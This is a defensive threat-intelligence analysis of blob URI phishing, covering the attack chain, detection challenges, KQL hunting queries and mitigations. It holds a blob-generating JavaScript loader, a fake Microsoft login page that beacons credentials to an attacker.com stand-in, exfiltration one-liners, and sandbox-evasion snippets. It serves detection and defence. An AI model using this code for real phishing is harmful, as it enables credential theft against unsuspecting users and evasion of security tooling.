# Blob URI Phishing: Complete Technical Analysis

> **Classification:** TLP:CLEAR  
> **Last Updated:** November 2025  
> **MITRE ATT&CK:** T1566.002, T1027.006

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Technical Background](#technical-background)
3. [Attack Methodology](#attack-methodology)
4. [Evasion Techniques](#evasion-techniques)
5. [Detection Challenges](#detection-challenges)
6. [Detection Engineering](#detection-engineering)
7. [Hunting Queries](#hunting-queries)
8. [Mitigation Strategies](#mitigation-strategies)
9. [References](#references)

---

## Executive Summary

Blob URI phishing represents a significant evolution in credential harvesting techniques, exploiting browser-native functionality to render phishing pages entirely in local memory. First observed in mid-2022 and increasingly prevalent in 2025, this technique effectively bypasses Secure Email Gateways (SEGs), URL reputation systems, and traditional phishing detection.

### Key Characteristics

| Attribute | Value |
|-----------|-------|
| **Attack Vector** | Email with link to legitimate intermediary site |
| **Payload Delivery** | JavaScript-generated blob URI in browser memory |
| **Detection Difficulty** | Very High—no server-hosted malicious content |
| **SEG Bypass Rate** | High—initial URLs are legitimate |
| **First Observed** | Mid-2022 |
| **Current Prevalence** | Increasing (2025) |

### Why This Attack is Critical

1. **No Malicious URL to Scan:** The phishing page exists only in the victim's browser memory
2. **Legitimate Intermediary Sites:** Attack chains begin with trusted domains (OneDrive, SharePoint)
3. **AI/ML Blind Spot:** Security models lack training data on blob URI patterns
4. **No Forensic Evidence:** Blob URIs are ephemeral and cannot be retrieved post-incident
5. **Bypass Traditional Defenses:** SEGs, URL filtering, and sandboxing are ineffective

---

## Technical Background

### What Are Blob URIs?

Blob URIs (also called Blob URLs or Object URLs) are browser-generated references to binary data stored temporarily in memory. They enable web applications to work with files, images, and other binary content without network requests.

#### Blob URI Format

```
blob:https://example.com/550e8400-e29b-41d4-a716-446655440000
      ├── Scheme: "blob:"
      ├── Origin: "https://example.com"
      └── UUID: Unique identifier for the blob object
```

#### Legitimate Use Cases

| Application | Use Case |
|-------------|----------|
| **YouTube** | Streaming video content locally |
| **Web Apps** | File upload previews |
| **Document Editors** | Temporary document rendering |
| **Media Players** | Audio/video playback |
| **Image Editors** | Canvas data manipulation |

### Browser API: URL.createObjectURL()

```javascript
// Creating a blob URI (legitimate example)
const htmlContent = '<html><body><h1>Hello World</h1></body></html>';
const blob = new Blob([htmlContent], { type: 'text/html' });
const blobUrl = URL.createObjectURL(blob);
// Result: blob:https://origin.com/550e8400-e29b-41d4-a716-446655440000

// Navigate to blob URL
window.location.href = blobUrl;

// Cleanup (should be called when done)
URL.revokeObjectURL(blobUrl);
```

### Key Properties of Blob URIs

| Property | Implication |
|----------|-------------|
| **Browser-specific** | Only accessible by the browser that created it |
| **Session-bound** | Revoked when tab closes or explicitly revoked |
| **No network request** | Content is purely local to browser memory |
| **Same-origin** | Inherits origin from creating page |
| **Temporary** | Cannot be bookmarked or shared |

---

## Attack Methodology

### Attack Chain Overview

```
┌──────────────────────────────────────────────────────────────────────────┐
│                      BLOB URI PHISHING ATTACK CHAIN                      │
└──────────────────────────────────────────────────────────────────────────┘

Phase 1: Email Delivery
├── Phishing email bypasses SEG (no malicious URLs)
├── Contains link to legitimate/allowlisted domain
└── Common lures: encrypted message, document access, financial alert

Phase 2: Legitimate Intermediary
├── Victim clicks link to trusted site (OneDrive, SharePoint, etc.)
├── SEG allows because domain is allowlisted
└── Victim sees familiar, trusted interface

Phase 3: Redirect Chain
├── Intermediary page contains embedded redirect
├── May involve multiple hops to avoid detection
└── Final redirect to attacker-controlled landing page

Phase 4: Blob URI Generation
├── Attacker's page contains JavaScript payload
├── JavaScript decodes Base64-encoded HTML
├── Creates blob from decoded content
├── Generates blob URI via URL.createObjectURL()
└── Redirects browser to blob URI

Phase 5: Credential Capture
├── Blob URI renders phishing page (OneDrive, Microsoft login)
├── Page exists ONLY in victim's browser memory
├── Victim enters credentials
├── JavaScript exfiltrates to attacker server

Phase 6: Post-Submission
├── Credentials sent via POST/GET to C2 server
├── Victim may be redirected to legitimate site
├── Blob URI is revoked or expires
└── No forensic evidence remains
```

### Detailed Technical Breakdown

#### Phase 1-2: Initial Access

**Email Example:**
```
Subject: [Secure] Encrypted message from accounting@company.com

You have received an encrypted message.

To view your message securely, click below:
[View Encrypted Message]
https://onedrive.live.com/download?resid=ABC123...

This message was sent via Microsoft Secure Messaging.
```

The initial URL points to a legitimate Microsoft domain, passing all reputation checks.

#### Phase 3: Redirect Chain

```
Step 1: onedrive.live.com/download?resid=ABC123
        ↓ (File download or redirect)
Step 2: attacker-domain.com/redirect.php?t=xyz
        ↓ (HTTP 302 redirect)
Step 3: blob-generator.attacker.com/payload.html
        ↓ (JavaScript execution)
Step 4: blob:https://blob-generator.attacker.com/uuid
        (Final phishing page in browser memory)
```

#### Phase 4: JavaScript Payload Analysis

```javascript
// Obfuscated payload (simplified for clarity)
(function() {
    // Base64-encoded phishing HTML
    var encodedPayload = "PCFET0NUWVBFIGh0bWw+CjxodG1sPgo8aGVhZD4K...";
    
    // Decode Base64
    var decodedHtml = atob(encodedPayload);
    
    // Create blob from HTML content
    var blob = new Blob([decodedHtml], { type: 'text/html' });
    
    // Generate blob URI
    var blobUrl = URL.createObjectURL(blob);
    
    // Navigate to blob URI
    window.location.replace(blobUrl);
})();
```

**Decoded Phishing Page Structure:**
```html
<!DOCTYPE html>
<html>
<head>
    <title>Sign in to your account</title>
    <!-- Microsoft branding CSS -->
    <style>
        /* Pixel-perfect Microsoft login replica */
    </style>
</head>
<body>
    <div class="login-container">
        <img src="data:image/svg+xml;base64,..." alt="Microsoft">
        <form id="login-form">
            <input type="email" name="email" placeholder="Email or phone">
            <input type="password" name="password" placeholder="Password">
            <button type="submit">Sign in</button>
        </form>
    </div>
    <script>
        document.getElementById('login-form').onsubmit = function(e) {
            e.preventDefault();
            var email = document.querySelector('[name="email"]').value;
            var password = document.querySelector('[name="password"]').value;
            
            // Exfiltrate credentials
            var img = new Image();
            img.src = 'https://attacker.com/collect.php?e=' + 
                      encodeURIComponent(email) + 
                      '&p=' + encodeURIComponent(password);
            
            // Redirect to legitimate site
            setTimeout(function() {
                window.location.href = 'https://login.microsoftonline.com';
            }, 1000);
        };
    </script>
</body>
</html>
```

#### Phase 5: Credential Exfiltration Methods

| Method | Description | Detection Difficulty |
|--------|-------------|---------------------|
| **Image Beacon** | `new Image().src = 'https://attacker.com?creds=...'` | Medium |
| **Fetch API** | `fetch('https://attacker.com', {method: 'POST', body: creds})` | Medium |
| **WebSocket** | Real-time exfiltration channel | High |
| **Hidden iframe** | POST to attacker server | Medium |

---

## Evasion Techniques

### Why Traditional Security Fails

```
┌─────────────────────────────────────────────────────────────────────────┐
│                    SECURITY CONTROL BYPASS ANALYSIS                     │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Secure Email Gateway (SEG)                                            │
│  ├── Initial URL is legitimate (onedrive.live.com) → PASS              │
│  ├── No malicious attachments → PASS                                   │
│  └── Reputation check passes → BYPASSED                                │
│                                                                         │
│  URL Filtering / Web Proxy                                             │
│  ├── Intermediary domains are legitimate → PASS                        │
│  ├── Blob URIs have no external URL to filter → BYPASSED               │
│  └── Cannot intercept in-browser JavaScript execution → BYPASSED       │
│                                                                         │
│  Sandbox / Detonation                                                  │
│  ├── Sandbox may not complete full redirect chain → LIMITED            │
│  ├── Timing-based evasion (delay blob generation) → BYPASSED           │
│  └── Browser fingerprinting to detect sandboxes → BYPASSED             │
│                                                                         │
│  AI/ML Phishing Detection                                              │
│  ├── Training data lacks blob URI examples → BYPASSED                  │
│  ├── Cannot analyze content that only exists in memory → BYPASSED      │
│  └── Visual similarity detection limited → PARTIALLY EFFECTIVE         │
│                                                                         │
│  URL Reputation Services                                               │
│  ├── Blob URIs are not submitted to reputation services → BYPASSED     │
│  ├── Initial URLs are legitimate → BYPASSED                            │
│  └── Attacker infrastructure may be newly registered → LIMITED         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Advanced Evasion Techniques

#### 1. Multi-Stage Redirects

```javascript
// Stage 1: Initial landing page
// Check for sandboxes/bots before proceeding
if (navigator.webdriver || window.callPhantom || window._phantom) {
    // Redirect to legitimate site (evade sandbox)
    window.location.href = 'https://microsoft.com';
} else {
    // Proceed with attack
    loadNextStage();
}
```

#### 2. Time-Delayed Execution

```javascript
// Delay blob generation to evade time-limited sandboxes
setTimeout(function() {
    generateBlobAndRedirect();
}, 30000);  // 30-second delay
```

#### 3. User Interaction Requirements

```javascript
// Require click/mousemove to proceed (evades automated analysis)
document.addEventListener('click', function() {
    generateBlobAndRedirect();
}, { once: true });
```

#### 4. Browser Fingerprinting

```javascript
// Only execute on real browsers, not headless/sandboxes
var canvas = document.createElement('canvas');
var gl = canvas.getContext('webgl');
var debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
var renderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL);

if (renderer.includes('SwiftShader') || renderer.includes('llvmpipe')) {
    // Likely sandbox - abort
    window.location.href = 'https://microsoft.com';
}
```

### Observed Campaign Lures

| Lure Theme | Intermediary Domain | Target |
|------------|---------------------|--------|
| Encrypted message | onedrive.live.com | Microsoft 365 credentials |
| Intuit tax account | office.com | Intuit credentials |
| Financial alert | sharepoint.com | Banking credentials |
| Document sharing | forms.office.com | Microsoft credentials |
| American Express | cdn.ampproject.org | Amex credentials |
| DocuSign | sway.office.com | DocuSign credentials |

---

## Detection Challenges

### Fundamental Limitations

1. **No URL to Analyze**
   - Blob URIs are browser-generated and session-specific
   - Cannot be crawled, scanned, or detonated externally
   - No network request for the final phishing page

2. **Legitimate Intermediaries**
   - Initial URLs point to Microsoft-owned domains
   - Allowlisted by most security controls
   - No static IOCs in email headers

3. **Ephemeral Evidence**
   - Blob data exists only in browser memory
   - Destroyed when tab closes
   - Cannot be retrieved for forensic analysis

4. **Limited Telemetry**
   - Most organizations don't log browser-level activity
   - JavaScript execution is not typically monitored
   - Endpoint visibility varies widely

### What Detection IS Possible

| Detection Point | Feasibility | Telemetry Required |
|----------------|-------------|-------------------|
| Email link patterns | Medium | EmailEvents |
| Redirect chain analysis | Medium | Web proxy logs |
| Credential submission | Medium | DeviceNetworkEvents |
| Post-compromise indicators | High | SigninLogs, AuditLogs |
| Browser process monitoring | High | Defender for Endpoint |

---

## Detection Engineering

### Detection Strategy Framework

Since we cannot directly observe blob URI generation, detection must focus on:

1. **Pre-Attack:** Email and URL patterns suggesting blob URI phishing
2. **Attack Window:** Browser behavior and network patterns
3. **Post-Compromise:** Authentication anomalies after email link clicks

### Required Telemetry

```
┌─────────────────────────────────────────────────────────────────────┐
│                     TELEMETRY REQUIREMENTS                          │
├─────────────────────────────────────────────────────────────────────┤
│ Critical:                                                           │
│ ├── Microsoft Defender for Endpoint (DeviceNetworkEvents)          │
│ ├── Microsoft Defender for Office 365 (EmailEvents, UrlClickEvents)│
│ ├── Azure AD Sign-in Logs (SigninLogs)                             │
│ └── Web Proxy Logs (if available)                                  │
│                                                                     │
│ Recommended:                                                        │
│ ├── DeviceFileEvents (browser file creation)                       │
│ ├── DeviceProcessEvents (browser process activity)                 │
│ └── DNS query logs                                                  │
│                                                                     │
│ Advanced:                                                           │
│ ├── Browser extension telemetry                                     │
│ ├── JavaScript execution monitoring                                 │
│ └── Memory forensics capability                                     │
└─────────────────────────────────────────────────────────────────────┘
```

### Detection Logic

#### Pattern 1: Email → Trusted Domain → Risky Sign-in

```
Condition:
1. User receives inbound email
2. User clicks link to trusted domain (onedrive, sharepoint, office)
3. Within 30 minutes, user has risky sign-in OR
4. Sign-in from unusual location/device

Alert: Potential blob URI phishing compromise
```

#### Pattern 2: Browser HTML File Creation

```
Condition:
1. Browser process (chrome.exe, msedge.exe, firefox.exe)
2. Creates HTML file in temp/download directory
3. Shortly after accessing blob.core.windows.net or similar

Alert: Possible HTML smuggling/blob URI activity
```

#### Pattern 3: Credential POST to Unusual Domain

```
Condition:
1. Browser process makes POST request
2. To domain not in baseline
3. Shortly after accessing Microsoft authentication pages

Alert: Potential credential exfiltration
```

---

## Hunting Queries

### Query 1: Email Link Click → Risky Sign-in Correlation

```kusto
// Detect sign-in anomalies following email link clicks to trusted domains
let TrustedIntermediaryDomains = dynamic([
    "onedrive.live.com", "sharepoint.com", "office.com",
    "sway.office.com", "forms.office.com", "blob.core.windows.net"
]);
let EmailClicks = UrlClickEvents
| where TimeGenerated > ago(24h)
| where ActionType == "ClickAllowed"
| extend ClickedDomain = extract(@"https?://([^/]+)", 1, Url)
| where ClickedDomain has_any (TrustedIntermediaryDomains)
| project ClickTime = TimeGenerated, AccountUpn, Url, ClickedDomain, NetworkMessageId;
SigninLogs
| where TimeGenerated > ago(24h)
| where ResultType == 0
| join kind=inner EmailClicks on $left.UserPrincipalName == $right.AccountUpn
| where TimeGenerated between (ClickTime .. ClickTime + 30m)
| where RiskLevelDuringSignIn in ("medium", "high")
    or RiskState == "atRisk"
    or isnotempty(RiskDetail)
| project
    SignInTime = TimeGenerated,
    UserPrincipalName,
    ClickTime,
    ClickedUrl = Url,
    SignInIP = IPAddress,
    SignInLocation = Location,
    RiskLevel = RiskLevelDuringSignIn,
    RiskDetail,
    AppDisplayName
```

### Query 2: Azure Blob Storage HTML Access

```kusto
// Detect access to HTML files hosted on Azure Blob Storage
DeviceNetworkEvents
| where TimeGenerated > ago(24h)
| where RemoteUrl has ".blob.core.windows.net"
| extend ParsedUrl = parse_url(RemoteUrl)
| extend BlobPath = tostring(ParsedUrl.Path)
| extend BlobHost = tostring(ParsedUrl.Host)
// Flag HTML files and suspicious paths
| where BlobPath has_any (".html", ".htm", "login", "signin", "verify", "auth", "secure")
    or BlobPath matches regex @"(?i)(login|sign|auth|verify|secure|account|password)"
| summarize
    AccessCount = count(),
    Devices = dcount(DeviceId),
    DeviceList = make_set(DeviceName, 10),
    FirstAccess = min(TimeGenerated),
    LastAccess = max(TimeGenerated)
    by BlobHost, BlobPath
| where AccessCount >= 1
| project
    BlobHost,
    BlobPath,
    AccessCount,
    Devices,
    DeviceList,
    FirstAccess,
    LastAccess
| order by AccessCount desc
```

### Query 3: Browser HTML File Creation (HTML Smuggling Detection)

```kusto
// Detect browsers creating HTML files (potential blob URI/HTML smuggling)
DeviceFileEvents
| where TimeGenerated > ago(24h)
| where InitiatingProcessFileName in~ ("chrome.exe", "msedge.exe", "firefox.exe", "brave.exe", "iexplore.exe")
| where FileName endswith ".html" or FileName endswith ".htm" or FileName endswith ".hta"
| where FolderPath has_any ("Downloads", "Temp", "AppData\\Local\\Temp", "INetCache", "Cache")
| extend FileCreatedTime = TimeGenerated
| join kind=leftouter (
    DeviceNetworkEvents
    | where TimeGenerated > ago(24h)
    | where RemoteUrl has_any ("blob.core.windows.net", "sharepoint.com", "onedrive.live.com")
    | project DeviceId, NetworkTime = TimeGenerated, RemoteUrl
) on DeviceId
| where abs(datetime_diff('second', FileCreatedTime, NetworkTime)) < 300
| project
    FileCreatedTime,
    DeviceName,
    FileName,
    FolderPath,
    RemoteUrl,
    InitiatingProcessFileName,
    InitiatingProcessCommandLine,
    SHA256
| order by FileCreatedTime desc
```

### Query 4: Credential Submission to Non-Standard Endpoints

```kusto
// Detect POST requests to unusual domains following Microsoft page access
let MicrosoftAuthDomains = dynamic([
    "login.microsoftonline.com", "login.microsoft.com", "login.live.com"
]);
DeviceNetworkEvents
| where TimeGenerated > ago(24h)
| where InitiatingProcessFileName in~ ("chrome.exe", "msedge.exe", "firefox.exe")
| where ActionType == "HttpConnectionInspected"
| extend Domain = extract(@"https?://([^/]+)", 1, RemoteUrl)
| where Domain !in (MicrosoftAuthDomains)
| where Domain !has "microsoft" and Domain !has "office" and Domain !has "azure"
| join kind=inner (
    DeviceNetworkEvents
    | where TimeGenerated > ago(24h)
    | where RemoteUrl has_any (MicrosoftAuthDomains)
    | project DeviceId, MicrosoftAccessTime = TimeGenerated
) on DeviceId
| where TimeGenerated between (MicrosoftAccessTime - 5m .. MicrosoftAccessTime + 5m)
| summarize
    RequestCount = count(),
    SuspiciousDomains = make_set(Domain, 10)
    by DeviceName, DeviceId, bin(TimeGenerated, 5m)
| where RequestCount >= 1
| project
    TimeGenerated,
    DeviceName,
    SuspiciousDomains,
    RequestCount
```

### Query 5: Comprehensive Blob URI Hunting

```kusto
// Multi-signal blob URI phishing detection
let TimeWindow = 24h;
// Get email link clicks to intermediary domains
let EmailClicks = UrlClickEvents
| where TimeGenerated > ago(TimeWindow)
| where Url has_any ("onedrive", "sharepoint", "office.com", "blob.core.windows.net")
| project ClickTime = TimeGenerated, AccountUpn, Url;
// Get blob storage access
let BlobAccess = DeviceNetworkEvents
| where TimeGenerated > ago(TimeWindow)
| where RemoteUrl has ".blob.core.windows.net"
| where RemoteUrl has_any (".html", ".htm", "login", "signin")
| extend AccountUpn = "" // Would need user correlation
| project BlobTime = TimeGenerated, DeviceName, RemoteUrl, AccountUpn;
// Get risky sign-ins
let RiskySignins = SigninLogs
| where TimeGenerated > ago(TimeWindow)
| where RiskLevelDuringSignIn in ("medium", "high") or RiskState == "atRisk"
| where ResultType == 0
| project SigninTime = TimeGenerated, UserPrincipalName, IPAddress, RiskLevelDuringSignIn;
// Correlate
EmailClicks
| join kind=leftouter RiskySignins on $left.AccountUpn == $right.UserPrincipalName
| where SigninTime between (ClickTime .. ClickTime + 1h)
| project
    ClickTime,
    AccountUpn,
    ClickedUrl = Url,
    SigninTime,
    SigninIP = IPAddress,
    RiskLevel = RiskLevelDuringSignIn
| order by ClickTime desc
```

---

## Mitigation Strategies

### Preventive Controls

#### 1. Browser Isolation

Deploy browser isolation for high-risk users:
- Renders web content in isolated containers
- Prevents JavaScript from accessing local resources
- Blocks credential theft even if phishing page loads

#### 2. Conditional Access: Compliant Device

Require managed/compliant devices for authentication:
- Unmanaged devices accessing blob URI phishing cannot authenticate
- Managed devices have endpoint protection to detect anomalies

#### 3. Enhanced Email Protection

```
Recommendations:
├── Enable Safe Links with URL detonation
├── Configure time-of-click protection
├── Block external HTML attachments
├── Enable impersonation protection
└── Configure anti-phishing policies
```

#### 4. Web Filtering Enhancements

- Block newly registered domains (< 30 days)
- Block uncategorized domains
- Enable SSL inspection where legally permitted
- Block blob.core.windows.net HTML access (if not business-critical)

#### 5. Endpoint Detection Rules

Create custom detection rules for:
- Browser processes creating HTML files in temp directories
- Network connections to blob storage followed by authentication
- Unusual POST requests from browser processes

### User Awareness Training

Train users to recognize:
- Unexpected "encrypted message" notifications
- Requests to enter Microsoft credentials after clicking email links
- URL bar showing `blob:` scheme (red flag)
- Multiple redirects before reaching login page

---

## References

### Primary Intelligence Sources

1. Cofense Intelligence. "Using Blob URLs to Bypass SEGs and Evade Analysis." May 2025.
2. Trustwave SpiderLabs. "HTML Smuggling: How Blob URLs are Abused to Deliver Phishing Content." August 2025.
3. Barracuda Networks. "New Phishing Techniques: ASCII QR Codes and Blob URIs." October 2024.
4. Microsoft Security Blog. "Inside the attack chain: Threat activity targeting Azure Blob Storage." October 2025.

### Technical References

- [MDN Web Docs: URL.createObjectURL()](https://developer.mozilla.org/en-US/docs/Web/API/URL/createObjectURL)
- [W3C File API: Blob URLs](https://www.w3.org/TR/FileAPI/#blob-url)
- [MITRE ATT&CK: HTML Smuggling (T1027.006)](https://attack.mitre.org/techniques/T1027/006/)

---

*Document Version: 1.0 | Last Updated: November 2025*
